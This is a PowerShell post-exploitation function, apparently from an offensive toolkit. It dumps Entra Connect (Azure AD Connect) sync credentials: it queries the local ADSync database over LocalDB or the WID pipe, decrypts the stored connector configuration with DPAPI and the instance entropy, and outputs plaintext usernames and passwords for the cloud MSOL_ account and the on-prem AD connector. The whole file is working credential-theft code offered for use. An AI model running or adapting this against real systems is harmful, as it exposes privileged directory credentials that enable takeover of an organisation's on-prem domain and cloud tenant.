function Invoke-AADConnectCreds {
<#
.SYNOPSIS
Extracts Entra Connect (AAD Connect) sync account credentials via DPAPI.

.DESCRIPTION
Connects to the local ADSync database, reads the encrypted connector
configuration, and decrypts the MSOL_ cloud connector and on-prem AD
connector credentials using DPAPI with the key-store entropy from the
ADSync instance.

Tries LocalDB first (Entra Connect V2), then the WID named pipe
(older Azure AD Connect V1).

Must run as NT AUTHORITY\SYSTEM or the ADSync service account.

Based on the technique from AADInternals (Get-AADIntSyncCredentials)
and Adam Chester's research.

.EXAMPLE
Invoke-AADConnectCreds
#>
    [CmdletBinding()]
    param()

    Add-Type -AssemblyName System.Security

    $connectionStrings = @(
        "Data Source=(localdb)\.\ADSync;Initial Catalog=ADSync",
        "Data Source=np:\\.\pipe\Microsoft##WID\tsql\query;Initial Catalog=ADSync"
    )

    $connection = $null
    foreach ($cs in $connectionStrings) {
        try {
            $conn = New-Object System.Data.SqlClient.SqlConnection
            $conn.ConnectionString = $cs
            $conn.Open()
            $connection = $conn
            break
        }
        catch {
            if ($conn) { $conn.Dispose() }
        }
    }

    if ($null -eq $connection) {
        Write-Error "Failed to connect to ADSync database via LocalDB or WID. Ensure you are running as SYSTEM on an Entra Connect server."
        return
    }

    $configReader = $null
    try {
        $configCmd = $connection.CreateCommand()
        $configCmd.CommandText = "SELECT instance_id, entropy FROM mms_server_configuration"
        $configReader = $configCmd.ExecuteReader()
        $instanceId = $null
        $keyStoreEntropy = $null

        if ($configReader.Read()) {
            $instanceId = [guid]$configReader["instance_id"]
            try {
                $keyStoreEntropy = [byte[]]$configReader["entropy"]
            }
            catch {}
        }
    }
    catch {
        # Swallow — the finally block closes the reader, then we try the fallback.
    }
    finally {
        if ($null -ne $configReader) { $configReader.Close() }
    }

    if ($null -eq $instanceId) {
        try {
            $fallbackCmd = $connection.CreateCommand()
            $fallbackCmd.CommandText = "SELECT instance_id FROM mms_server_configuration"
            $instanceId = [guid]$fallbackCmd.ExecuteScalar()
        }
        catch {
            $connection.Close()
            Write-Error "Failed to query mms_server_configuration: $_"
            return
        }
    }

    if ($null -eq $instanceId) {
        $connection.Close()
        Write-Error "No instance_id found in mms_server_configuration."
        return
    }

    $agents = @()
    $reader = $null
    try {
        $agentCmd = $connection.CreateCommand()
        $agentCmd.CommandText = @"
SELECT ma_type, subtype, private_configuration_xml, encrypted_configuration
FROM mms_management_agent
"@
        $reader = $agentCmd.ExecuteReader()

        while ($reader.Read()) {
            $agents += @{
                MaType          = $reader["ma_type"].ToString()
                SubType         = $reader["subtype"].ToString()
                PrivateXml      = $reader["private_configuration_xml"].ToString()
                EncryptedConfig = $reader["encrypted_configuration"].ToString()
            }
        }
    }
    catch {
        Write-Error "Failed to query mms_management_agent: $_"
        return
    }
    finally {
        if ($null -ne $reader) { $reader.Close() }
        $connection.Close()
    }

    $targetAgents = $agents | Where-Object {
        $_.MaType -eq "AD" -or
        $_.SubType -like "*Azure Active Directory*" -or
        $_.SubType -like "*Microsoft Entra*"
    }

    if ($targetAgents.Count -eq 0) {
        Write-Error "No AD or Entra ID connectors found in ADSync configuration."
        return
    }

    function Decrypt-ADSyncConfig {
        param(
            [string]$EncryptedConfig,
            [guid]$InstanceId,
            [byte[]]$KeyStoreEntropy
        )

        $encryptedXml = [xml]$EncryptedConfig
        $encryptedNodes = $encryptedXml.SelectNodes("//encrypted-attributes/attribute")

        if (-not $encryptedNodes -or $encryptedNodes.Count -eq 0) {
            return $null
        }

        if ($null -ne $KeyStoreEntropy -and $KeyStoreEntropy.Length -gt 0) {
            $entropy = $KeyStoreEntropy
        }
        else {
            $entropy = [System.Text.Encoding]::Unicode.GetBytes($InstanceId.ToString().ToUpper())
        }

        $decryptedPairs = @{}
        foreach ($node in $encryptedNodes) {
            $name = $node.GetAttribute("name")
            $encValue = $node.InnerText

            if ([string]::IsNullOrEmpty($encValue)) {
                continue
            }

            $encBytes = [Convert]::FromBase64String($encValue)

            try {
                $decBytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
                    $encBytes,
                    $entropy,
                    [System.Security.Cryptography.DataProtectionScope]::LocalMachine
                )
                $decryptedPairs[$name] = [System.Text.Encoding]::Unicode.GetString($decBytes)
            }
            catch {
                $decryptedPairs[$name] = "(decryption failed: $_)"
            }
        }

        return $decryptedPairs
    }

    foreach ($agent in $targetAgents) {
        $isCloud = $agent.SubType -like "*Azure Active Directory*" -or $agent.SubType -like "*Microsoft Entra*"

        $decrypted = Decrypt-ADSyncConfig `
            -EncryptedConfig $agent.EncryptedConfig `
            -InstanceId $instanceId `
            -KeyStoreEntropy $keyStoreEntropy

        if ($null -eq $decrypted) {
            continue
        }

        $output = [PSCustomObject]@{
            ConnectorType = if ($isCloud) { "Cloud (Entra ID)" } else { "On-Prem AD" }
            Domain        = ""
            Username      = ""
            Password      = ""
        }

        if ($isCloud) {
            $output.Domain   = if ($decrypted.ContainsKey("TenantDomain")) { $decrypted["TenantDomain"] } else { "" }
            $output.Username = if ($decrypted.ContainsKey("UserName")) { $decrypted["UserName"] } else { "" }
            $output.Password = if ($decrypted.ContainsKey("Password")) { $decrypted["Password"] } else { "" }
        }
        else {
            $privateXml = [xml]$agent.PrivateXml
            $forestNode = $privateXml.SelectSingleNode("//adma-configuration/forest-name")
            if ($forestNode) {
                $output.Domain = $forestNode.InnerText
            }
            $output.Username = if ($decrypted.ContainsKey("forest-login-user")) { $decrypted["forest-login-user"] } else { "" }
            $output.Password = if ($decrypted.ContainsKey("forest-login-password")) { $decrypted["forest-login-password"] } else { "" }
        }

        Write-Output $output
    }
}
